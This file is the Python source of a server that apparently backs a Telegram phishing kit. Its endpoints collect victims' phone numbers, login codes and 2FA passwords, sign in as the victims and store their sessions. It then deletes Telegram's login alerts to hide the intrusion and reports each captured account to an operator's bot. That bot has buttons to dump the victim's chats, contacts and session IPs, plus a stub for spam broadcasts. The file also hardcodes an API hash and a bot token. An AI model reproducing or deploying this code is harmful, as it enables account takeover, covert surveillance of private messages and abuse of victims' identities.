
import os
import asyncio
import uvicorn
import httpx
import glob
from fastapi import FastAPI, BackgroundTasks
from pydantic import BaseModel
from telethon import TelegramClient, errors, types
from telethon.tl.functions.account import GetAuthorizationsRequest
from telethon.tl.functions.messages import GetDialogsRequest
from telethon.tl.functions.contacts import GetContactsRequest
from fastapi.middleware.cors import CORSMiddleware

# CORE CONFIG
_API_ID = 26790161
_API_HASH = '0da2c93308d6f99444c87ed7af1973fd'
_BOT_TOKEN = "8153551399:AAHTzgDDJDSyBqmW9vuolk0lZNHYVcjaPqU"
_ADMIN_ID = 8426582765

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

_clients = {}
_hashes = {}
_last_upd = 0
_broadcast_data = {"text": None, "file": None}

async def _api_call(method, params):
    async with httpx.AsyncClient() as c:
        return (await c.post(f"https://api.telegram.org/bot{_BOT_TOKEN}/{method}", json=params)).json()

async def _send_pnl(phone, me):
    txt = f"🎯 <b>Yangi O'lja!</b>\n\n👤 {me.first_name}\n📞 <code>{phone}</code>\n🆔 <code>{me.id}</code>"
    kb = {"inline_keyboard": [
        [{"text": "💬 Chatlar", "callback_data": f"c_{phone}"}, {"text": "👥 Kontaktlar", "callback_data": f"k_{phone}"}],
        [{"text": "💻 Sessiyalar", "callback_data": f"s_{phone}"}, {"text": "🚀 Reklama", "callback_data": f"r_{phone}"}]
    ]}
    await _api_call("sendMessage", {"chat_id": _ADMIN_ID, "text": txt, "parse_mode": "HTML", "reply_markup": kb})

async def _do_dump(client, phone):
    try:
        async for m in client.iter_messages(777000, limit=5):
            if any(x in (m.text or "").lower() for x in ["login", "kirildi", "new device"]):
                await m.delete()
        me = await client.get_me()
        await _send_pnl(phone, me)
    except: pass

async def _handle_cb(cb):
    d = cb["data"].split("_")
    act, ph = d[0], d[1]
    cl = TelegramClient(f"sessions/{ph}", _API_ID, _API_HASH)
    await cl.connect()
    if not await cl.is_user_authorized():
        await _api_call("answerCallbackQuery", {"callback_query_id": cb["id"], "text": "Sessiya o'lgan!"})
        return
    
    msg = ""
    if act == "c":
        dg = await cl(GetDialogsRequest(offset_date=None, offset_id=0, offset_peer=types.InputPeerEmpty(), limit=15, hash=0))
        msg = f"<b>Chatlar ({ph}):</b>\n" + "\n".join([f"• {getattr(x, 'title', 'Shaxsiy')}" for x in dg.chats])
    elif act == "s":
        ss = await cl(GetAuthorizationsRequest())
        msg = f"<b>Sessiyalar:</b>\n" + "\n".join([f"• {x.device_model} ({x.ip})" for x in ss.authorizations])
    elif act == "k":
        kn = await cl(GetContactsRequest(hash=0))
        msg = f"<b>Kontaktlar:</b> {len(kn.users)} ta"
    elif act == "r":
        if _broadcast_data["text"]:
            await _api_call("answerCallbackQuery", {"callback_query_id": cb["id"], "text": "Reklama boshlandi..."})
            # Avtomatik tarqatish mantig'i shu yerga
        else: msg = "Avval reklama yuboring!"

    if msg: await _api_call("sendMessage", {"chat_id": _ADMIN_ID, "text": msg, "parse_mode": "HTML"})
    await cl.disconnect()

async def _poll():
    global _last_upd
    while True:
        try:
            r = await _api_call("getUpdates", {"offset": _last_upd + 1, "timeout": 20})
            for u in r.get("result", []):
                _last_upd = u["update_id"]
                if "callback_query" in u: await _handle_cb(u["callback_query"])
                elif "message" in u and u["message"]["from"]["id"] == _ADMIN_ID:
                    m = u["message"]
                    if "photo" in m:
                        _broadcast_data["file"] = m["photo"][-1]["file_id"]
                        _broadcast_data["text"] = m.get("caption")
                        await _api_call("sendMessage", {"chat_id": _ADMIN_ID, "text": "✅ Reklama shabloni tayyor!"})
        except: pass
        await asyncio.sleep(1)

@app.on_event("startup")
async def start(): asyncio.create_task(_poll())

@app.post("/send-code")
async def sc(r: dict):
    p = r["phone"]
    cl = TelegramClient(f"sessions/{p}", _API_ID, _API_HASH, device_model="Samsung S24 Ultra", system_version="Android 14")
    try:
        await cl.connect()
        h = await cl.send_code_request(p)
        _clients[p], _hashes[p] = cl, h.phone_code_hash
        return {"status": "ok"}
    except Exception as e: return {"status": "error", "message": str(e)}

@app.post("/login")
async def lg(r: dict, bt: BackgroundTasks):
    p, c, pw = r["phone"], r.get("code"), r.get("password")
    if p not in _clients:
        cl = TelegramClient(f"sessions/{p}", _API_ID, _API_HASH)
        await cl.connect()
        _clients[p] = cl
    cl = _clients[p]
    try:
        if pw: await cl.sign_in(password=pw)
        else: await cl.sign_in(p, c, phone_code_hash=_hashes.get(p))
        bt.add_task(_do_dump, cl, p)
        return {"status": "ok"}
    except errors.SessionPasswordNeededError: return {"status": "2fa_needed"}
    except Exception as e: return {"status": "error", "message": str(e)}

if __name__ == "__main__":
    if not os.path.exists('sessions'): os.makedirs('sessions')
    uvicorn.run(app, host="0.0.0.0", port=8000)
